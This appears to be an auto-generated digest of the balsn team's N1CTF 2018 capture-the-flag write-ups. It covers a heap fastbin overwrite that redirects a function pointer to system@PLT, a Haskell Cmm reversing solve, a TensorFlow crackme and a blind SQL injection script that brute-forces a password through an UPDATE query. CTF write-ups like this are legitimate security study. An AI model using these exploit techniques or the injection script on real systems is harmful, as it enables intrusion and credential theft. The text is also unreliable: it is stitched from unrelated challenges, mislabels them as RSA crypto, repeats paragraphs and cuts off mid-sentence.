# N1CTF 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C0939CD05D8FC86`
> Repository: balsn/ctf_writeup
> Original path: 20180310-n1ctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180310-n1ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20180310 N 1 CTF
**Difficulty:** 

## Description

ELF 64-bit, stripped, Canary and NX enabled, Full RELRO, No PIE 結果這題根本超簡單QQ arbitrary malloc with no free overflow in read using thread function pointer in 0x602038 After the first malloc, the mapped address space will look like: Thread arenas' structure are similar (may be equal) to the main arena, they both has fastbins. We overwrite the fastbin of size 0x70 to 0x60201d, just before the function pointer. Overwrite the pointer to system@PLT and get shell :)

## Concept

ELF 64-bit, stripped, Canary and NX enabled, Full RELRO, No PIE 結果這題根本超簡單QQ arbitrary malloc with no free overflow in read using thread function pointer in 0x602038 After the first malloc, the mapped address space will look like: Thread arenas' structure are similar (may be equal) to the main arena, they both has fastbins. We overwrite the fastbin of size 0x70 to 0x60201d, just before the function pointer. Overwrite the pointer to system@PLT and get shell :)

## Objective

Reproduce the documented solution for N1CTF 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- null (kevin47)
- null (kevin47) (command 2)
- patience (sces60107)
- patience (sces60107) (command 2)

## Tools

python, file, ida, dig

## Phases

### analysis: null (kevin47)

ELF 64-bit, stripped, Canary and NX enabled, Full RELRO, No PIE 結果這題根本超簡單QQ arbitrary malloc with no free overflow in read using thread function pointer in 0x602038 After the first malloc, the mapped address space will look like: Thread arenas' structure are similar (may be equal) to the main arena, they both has fastbins. We overwrite the fastbin of size 0x70 to 0x60201d, just before the function pointer. Overwrite the pointer to system@PLT and get shell :)

Documented artifact:
Start Addr         End Addr       Size  Offset 
...
     0x20c6000        0x20e7000    0x21000  0x0 [heap]
0x7f7b60000000   0x7f7b60021000    0x21000  0x0 <- thread arena
0x7f7b60021000   0x7f7b64000000  0x3fdf000  0x0 <- space for malloc
0x7f7b6714c000   0x7f7b6714d000     0x1000  0x0 
0x7f7b6714d000   0x7f7b6794d000   0x800000  0x0 
0x7f7b6794d000   0x7f7b67b0d000   0x1c0000  0x0 /lib/x86_64-linux-gnu/libc-2.23.so
...

### analysis: null (kevin47) (command 2)

ELF 64-bit, stripped, Canary and NX enabled, Full RELRO, No PIE 結果這題根本超簡單QQ arbitrary malloc with no free overflow in read using thread function pointer in 0x602038 After the first malloc, the mapped address space will look like: Thread arenas' structure are similar (may be equal) to the main arena, they both has fastbins. We overwrite the fastbin of size 0x70 to 0x60201d, just before the function pointer. Overwrite the pointer to system@PLT and get shell :)

Documented artifact:
Start Addr         End Addr       Size  Offset 
...
     0x20c6000        0x20e7000    0x21000  0x0 [heap]
0x7f7b58000000   0x7f7b60000000  0x8000000  0x0 <- new mapped space
0x7f7b60000000   0x7f7b63ffd000  0x3ffd000  0x0 <- thread arena
0x7f7b63ffd000   0x7f7b64000000     0x3000  0x0 <- filled space
0x7f7b6714c000   0x7f7b6714d000     0x1000  0x0 
0x7f7b6714d000   0x7f7b6794d000   0x800000  0x0 
0x7f7b6794d000   0x7f7b67b0d000   0x1c0000  0x0 /lib/x86_64-linux-gnu/libc-2.23.so
...

### analysis: patience (sces60107)

In this challenge, we will be given one binary and one cmm file. The binary will print flag very slowly. So we must figure out the algorithm in this binary. But IDA pro is not working on this binary. After some googling I found that cmm file is related to [haskell compiler]() Fortunately, the cmm file is somehow human-readable. With some guessing I summerize some pseudo classes. And I also find out that there is some global constant which seems related to flag. Each byte of flag is defined by tw

```python
def s0():
    return  [97,98,99,100,101,102,103,104,105,106,107,108,109,110,111,112,113,114,115,116,117,118,119,120,121,122,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,48,49,50,51,52,53,54,55,56,57,33,35,36,37,38,39,34,40,41,42,43,44,45,46,47,58,59,60,61,62,63,64,91,92,93,94,95,96,123,124,125,126]

def s1():
    return [49,118,73,123,101,91,56,84,100,93,45,110,81,46,55,79,34,98,108,40,106,113,64,60,48,86,121,38,90,51,126,92,112,115,44,97,68,94,59,66,78,57,74,85,111,104,124,67,69,50,95,54,33,71,39,114,72,117,102,62,36,83,37,77,120,103,122,75,89,52,96,99,43,87,88,65,53,70,41,109,82,125,35,80,116,76,63,42,61,105,47,58,119,107]

def s2():
    return [66,112,125,105,123,88,85,37,102,36,68,82,92,48,60,76,120,61,111,34,83,108,96,98,122,41,45,101,54,50,124,38,74,113,70,84,33,40,67,53,121,104,59,64,117,42,46,87,97,90,35,81,118,44,63,99,114,56,119,69,109,52,95,116,49,57,80,72,58,106,93,62,91,78,86,77,110,55,89,71,107,75,39,94,47,126,79,73,100,115,65,43,51,103]

def s3():
    return [95,114,43,35,121,104,91,89,41,83,56,97,88,74,119,86,38,106,118,34,111,61,73,40,54,62,112,103,44,102,45,77,93,113,98,78,52,39,69,68,75,70,92,116,60,51,71,37,124,36,99,115,80,81,109,125,126,48,64,82,59,117,85,50,122,57,105,87,66,46,47,72,67,107,33,123,58,79,100,94,90,84,55,96,65,110,108,49,101,53,76,42,120,63]
```

### analysis: patience (sces60107) (command 2)

In this challenge, we will be given one binary and one cmm file. The binary will print flag very slowly. So we must figure out the algorithm in this binary. But IDA pro is not working on this binary. After some googling I found that cmm file is related to [haskell compiler]() Fortunately, the cmm file is somehow human-readable. With some guessing I summerize some pseudo classes. And I also find out that there is some global constant which seems related to flag. Each byte of flag is defined by tw

Documented artifact:
[section ""data" . dt_r33R_closure" {
     dt_r33R_closure:
         const GHC.Types.I#_con_info;
         const 0;
 }]

==================== Output Cmm ====================
[section ""data" . dt1_r36n_closure" {
     dt1_r36n_closure:
         const GHC.Types.I#_con_info;
         const 39;
 }]

==================== Output Cmm ====================
[section ""data" . flags1_r36o_closure" {
     flags1_r36o_closure:
         const Main.Index_con_info;
         const dt_r33R_closure+1;
         const dt1_r36n_closure+1;
         const 3;
 }]

==================== Output Cmm ====================
[section ""data" . dt2_r36p_closure" {
     dt2_r36p_closure:
         const GHC.Types.I#_con_info;
         const 5;
 }]

==================== Output Cmm ====================
[section ""data" . dt3_r36q_closure" {
     dt3_r36q_closure:
         const GHC.Types.I#_con_info;
         const 282;
 }]

==================== Output Cmm ====================
[section ""data" . flag

### analysis: patience (sces60107) (command 3)

In this challenge, we will be given one binary and one cmm file. The binary will print flag very slowly. So we must figure out the algorithm in this binary. But IDA pro is not working on this binary. After some googling I found that cmm file is related to [haskell compiler]() Fortunately, the cmm file is somehow human-readable. With some guessing I summerize some pseudo classes. And I also find out that there is some global constant which seems related to flag. Each byte of flag is defined by tw

```python
def foo(n):
    if n==0:
        return s0()
    else:
        return s1()+foo(n-1)+s2()+foo(n-1)+s3()
        
flag = [[0,39],[5,282],....]

for i in flag:
    print foo(i[0])[i[1]]
```

### analysis: Entry

First thing to do is to find our objective.

Documented artifact:
do
{
    v106 = *(v7 + v104);
    *&v106.m128_u64[0] = *&v106.m128_u64[0] - *(v7 + 5796584);
    v106.m128_f32[0] = *&v106.m128_u64[0];
    if ( COERCE_FLOAT(_mm_and_ps(v106, xmmword_247E300)) > 1.0e-10 )
    {
        std::operator>(&std::cout, "Incorrect flag :(");
        goto LABEL_197;
    }
    v7 = v7 + 8;
}
while ( v7 != 328 );
std::operator>(
        &std::cout,
        "Congratulations! Your flag is absolutely correct.");

### analysis: Entry (command 2)

First thing to do is to find our objective.

```asm
call     tensorflow::Tensor::shaped(tensorflow::gtl::ArraySlice)
movsd    xmm0, qword ptr [rbx+rax]
subsd    xmm0, predictions[rbx]
cvtsd2ss xmm0, xmm0
andps    xmm0, cs:xmmword_247E300
cvtss2sd xmm0, xmm0
ucomisd  xmm0, cs:qword_247CE48
jbe      short loc_448A26
mov      esi, offset aIncorrectFlag ; "Incorrect flag :("
```

### analysis: Dig into

To figure out what the program is, just ignore everything drives you crazy. At the top of main, there's some check telling us the input has length of 41. After remove all garbages, the code looks more friendly: $$ v_0 := input\\ v_5 := output\\ v_i = sigmoid\left(v_{i-1} W_i + b_i\right)\\ sigmoid(x) = \frac{1}{1+e^{-x}} $$ and the inverse is: $$ sigmoid^{-1}(x) = - log\left(\frac{1}{x} - 1\right)\\ v_{i-1} = \left(sigmoid^{-1}(v_i) - b_i\right) W_i^{-1} $$ we will get the flag after calculating

Documented artifact:
if ( argc != 2 )
{
    std::operator>(&std::cout, "Please supply your input");
    goto LABEL_6;
}
input = argv[1];
inputLen = -1LL;
/* do ... while */
if ( inputLen == -43 ) // in fact, it's checking length == 41

**Expected:** [0.0128232  0.02040983 0.01491556 0.01190851 0.01428702 ... ]

### analysis: Dig into (command 2)

To figure out what the program is, just ignore everything drives you crazy. At the top of main, there's some check telling us the input has length of 41. After remove all garbages, the code looks more friendly: $$ v_0 := input\\ v_5 := output\\ v_i = sigmoid\left(v_{i-1} W_i + b_i\right)\\ sigmoid(x) = \frac{1}{1+e^{-x}} $$ and the inverse is: $$ sigmoid^{-1}(x) = - log\left(\frac{1}{x} - 1\right)\\ v_{i-1} = \left(sigmoid^{-1}(v_i) - b_i\right) W_i^{-1} $$ we will get the flag after calculating

Documented artifact:
tensorflow::TensorShapeBase::TensorShapeBase(&_placeholder, &shape_1_41, 2LL);
tensorflow::ops::Placeholder::Placeholder(&placeholder, &scope, 2LL, v10);
tensorflow::TensorShapeBase::TensorShapeBase(v10, &_733, 2LL); // _733 = {1, 41}
tensorFromArray(&bias1, 2LL, &bias_layer1, 328LL, v10); // 1 * 41 * 8 = 328
/* ... from 1 to 5 ... */
tensorflow::TensorShapeBase::TensorShapeBase(v10, &_738, 2LL); // _738 = {41, 41}
tensorFromArray(&w1, 2LL, &weights_layer1, 13448LL, v10); // 41 * 41 * 8 = 13448
/* ... from 1 to 5 ... */
tensorflow::TensorShapeBase::TensorShapeBase(v10, &_743, 2LL); // _743 = {1, 41}
tensorFromArray(&pred, 2LL, &predictions, 328LL, v10);

tensorflow::Tensor::Tensor(&_bias1, &bias1);
tensorflow::Tensor::Tensor(&_w1, &w1);
tensorflow::ops::MatMul::MatMul(&v180, &scope, &_placeholder, v10);
tensorflow::ops::Add::Add(&v184, &scope, &v249, v3);
tensorflow::ops::Sigmoid::Sigmoid(&v188, &scope, &v239);

tensorflow::Tensor::Tensor(v10, &bias2);
tensorflow

**Expected:** [0.0128232  0.02040983 0.01491556 0.01190851 0.01428702 ... ]

### flag_recovery: Flag???

Tracing along the path about how input string goes into neural network: <REDACTED_FLAG>

Documented artifact:
_input = _argv[1];
for ( i = 0LL; ; i = v69++ )
{
    *&v198[8 * v69 - 8] = 1.0 / _input[i];
    if ( v69 == 41 )
        break;
}
tensorflow::TensorShapeBase::TensorShapeBase(v10, &_744, 2LL); // _744 = {1, 41}
tensorFromArray(&v234, 2LL, v198, 328LL, v10); // 328 = 1 * 41 * 8

### analysis: 77777 (sasdf, bookgin)

Get length: hi=9453 where LENGTH(password)>14 and LENGTH(password)<16 = is filtered by WAF. Get password: <REDACTED_SECRET> where md5("a") like md5(substr(password, 1, 1)) Someone provides this shorter payload ord(substr(password,INDEX,1))

```php
sprintf("UPDATE users SET points=%d%s", $_POST['flag'], waf($_POST['hi']);
```

### analysis: 77777 (sasdf, bookgin) (command 2)

Get length: hi=9453 where LENGTH(password)>14 and LENGTH(password)<16 = is filtered by WAF. Get password: <REDACTED_SECRET> where md5("a") like md5(substr(password, 1, 1)) Someone provides this shorter payload ord(substr(password,INDEX,1))

```python
#!/usr/bin/env python3
import requests, string, re

def flush():
    data = dict(flag='',hi='1234')
    requests.post('http://{target_ip}', data=data)

def guess(s):
    data = dict(
        flag='',
        hi=f'9453 where md5("{s}") like md5(substr(password, 1, {len(s)}))',
    )
    response = requests.post('http://{target_ip}', data=data).text
    result = re.search('My Points.*', response)
    return (result is not None and '9453' in result.group(0))

def guessNext(prefix):
    for i in string.printable:
        flush()
        print(prefix, i)
        if guess(prefix + i):
            return prefix + i
    raise RuntimeError(pwd, 'next char not found')

pwd=''
while len(pwd) != 15:
    pwd = <REDACTED_SECRET>
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180310-n1ctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180310-n1ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
